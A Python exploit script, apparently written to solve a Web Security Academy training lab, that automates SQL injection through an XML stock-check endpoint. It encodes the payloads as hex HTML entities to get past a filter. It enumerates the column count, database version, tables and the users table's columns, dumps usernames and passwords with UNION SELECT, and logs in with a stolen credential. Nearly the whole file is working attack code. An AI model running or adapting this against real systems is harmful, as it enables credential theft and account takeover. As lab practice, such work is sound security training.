# python sql_injection_solution_18.py -t https://0af900bb039e599080bfc1e300ad000c.web-security-academy.net/ --proxy http://127.0.0.1:8080

import re
import urllib.parse
import argparse
import time
# pip install httpx[http2]
import httpx   # Thay vì requests

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        
        # Tạo httpx Client với HTTP/2
        self.session = httpx.Client(
            http2=True,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=True # Tự động follow redirect
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def fetch_url(self):
        url = self.url + "/"
        self.session.get(url)
        self.domain = self.url.replace('https://', '').replace('http://', '').split('/')[0]
        print(f"[!] DEBUG domain: {self.domain}")

    def hex_entities(self, text):
        """
        Encode chuỗi thành HTML entities dạng hex.
        Ví dụ: 'SELECT' → '&#x53;&#x45;&#x4C;&#x45;&#x43;&#x54;'
        """
        return ''.join(f'&#x{ord(c):x};' for c in text)

    def dec_entities(self, text):
        """
        Encode chuỗi thành HTML entities dạng decimal.
        Ví dụ: 'SELECT' → '&#83;&#69;&#76;&#69;&#67;&#84;'
        """
        return ''.join(f'&#{ord(c)};' for c in text)

    def send_payload(self, query):
        url = f"{self.url}/product/stock"
        
        xml_body = f"""<?xml version="1.0" encoding="UTF-8"?><stockCheck><productId>{query}</productId><storeId>3</storeId></stockCheck>"""
        print(f"[!] DEBUG: {xml_body}")

        res = self.session.post(url, content=xml_body)
        return res

    def find_number_column(self):
        i = 1
        while True:
            res = self.send_payload(
                query=self.hex_entities(f"1 ORDER BY {i} --")
            )

            match = re.findall(r"\b0 units\b", res.text)
        
            if match:                      # Có "0 units" → query thất bại
                number_column = i - 1
                return number_column       # Dừng, trả về số cột đúng
            i += 1                         # Không có "0 units" → tiếp tục

    def extract_results(self, html):
        match = re.findall(r"(?<=Results:\s).*(?=\s)", html)
        return match

    def login(self, username, password):
        # Clear cookies
        self.session.cookies.clear()
        
        login_url = f"{self.url}/login"
        print(f"\n[*] Step 1: fetch url: {login_url} to get csrf token.")

        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        if not csrf_token:
            print("[-] ERROR: Cannot found CSRF Token in Login page.")
            return False

        print(f"[*] Login with username: {username} and password: {password}")
        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        # httpx: POST với data= (giống requests)
        res_post = self.session.post(login_url, data=data)
        
        if "Log out" in res_post.text or "My account" in res_post.text:
            print("[+] Login successfully!")
            return True

        print("[-] Login failed!")
        return False


def main():
    parser = argparse.ArgumentParser(description="Lab: SQL injection with filter bypass via XML encoding")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)
    exploit_bot.fetch_url()
    print(f"\n[*] Results exploit")
    number_column = exploit_bot.find_number_column()
    print(f"[*] Number of column in query: {number_column}")

    database_version = exploit_bot.send_payload(
        query=exploit_bot.hex_entities("1 UNION SELECT 'Results: ' || version() --")
    )

    print(f"[*] Database version: {exploit_bot.extract_results(database_version.text)}")

    database_tables = exploit_bot.send_payload(
        query=exploit_bot.hex_entities("1 UNION SELECT 'Results: ' || string_agg(table_name, ', ') FROM information_schema.tables WHERE table_schema='public' --")
    )

    print(f"[*] Database tables: {exploit_bot.extract_results(database_tables.text)}")

    columns_table_users = exploit_bot.send_payload(
        query=exploit_bot.hex_entities(f"1 UNION SELECT 'Results: ' || string_agg(column_name, ', ') FROM information_schema.columns WHERE table_name='users' --")
    )
    print(f"[*] Columns table users: {exploit_bot.extract_results(columns_table_users.text)}")

    data_users = exploit_bot.send_payload(
        query=exploit_bot.hex_entities(f"1 UNION SELECT 'Results: ' || username || '~' || password FROM users --")
    )
    print(f"[*] Data table users: {exploit_bot.extract_results(data_users.text)}")

    username = exploit_bot.extract_results(data_users.text)[2].split('~')[0]
    password = exploit_bot.extract_results(data_users.text)[2].split('~')[1]
    exploit_bot.login(username=username, password=password)

if __name__ == "__main__":
    main()